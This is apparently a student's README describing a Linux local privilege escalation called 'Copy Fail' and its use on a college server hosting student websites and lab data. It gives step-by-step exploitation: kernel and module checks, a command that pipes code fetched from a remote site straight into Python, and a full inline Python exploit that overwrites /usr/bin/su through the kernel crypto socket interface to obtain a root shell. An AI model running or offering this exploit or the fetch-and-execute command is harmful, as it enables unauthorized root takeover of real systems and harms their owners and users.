# This is a Readme file explains how our college servers and systems are not upgraded when there is a patch is availiable 

## Copy Fail Vulnerability

- This is a Local privileage escalation vulnerability where the user runs a script to promote himself to root access by changing any readable files suid 
- This shows the weak linux crypto-system that can be exploited when you have an initial access to the servers 

## What I've Done

- The first thing I noticed on this vulnerability is it works on every linux system that is working in the world
- The main thing i noiced is the kernel versions that are affected 
- So I had initial access to this server which contains foundation lab details and websites that are  hosted by students during their first year.
- The default user has many restrictions like file permissions,folder permissions and file creation problems.
- so the script cannot be executed from a folder or a file 
- it should be executed via the terminal only 

## Exploitation

### Steps 

- Check for the version of kernel 

    ```uname -r```
- Find the vulnerable module is present or not 
   
    ```modinfo algif_aead```
- If you have file permission access

    ```curl -s https://copy.fail/exp | python3```
    
    run the above command to execute the exploiation code.

- If not 

    ```
    python3 -c "
    import os as g,zlib,socket as s
    def d(x):return bytes.fromhex(x)
    def c(f,t,c):
    a=s.socket(38,5,0);a.bind(('aead','authencesn(hmac(sha256),cbc(aes))'));h=279;v=a.setsockopt;v(h,1,d('0800010000000010'+'0'*64));v(h,5,None,4);u,_=a.accept();o=t+4;i=d('00');u.sendmsg([b'A'*4+c],[(h,3,i*4),(h,2,b'\x10'+i*19),(h,4,b'\x08'+i*3),],32768);r,w=g.pipe();n=g.splice;n(f,w,o,offset_src=0);n(r,u.fileno(),o)
    try:u.recv(8+t)
    except:0
    f=g.open('/usr/bin/su',0);i=0;e=zlib.decompress(d('78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675c44c7e56c3ff593611fcacfa499979fac5190c0c0c0032c310d3'))
    while i<len(e):c(f,i,e[i:i+4]);i+=4
    g.system('su')
    "
    ```

    Use this code to run using the terminal 

## Proof

![Proof_image](images/image.png)
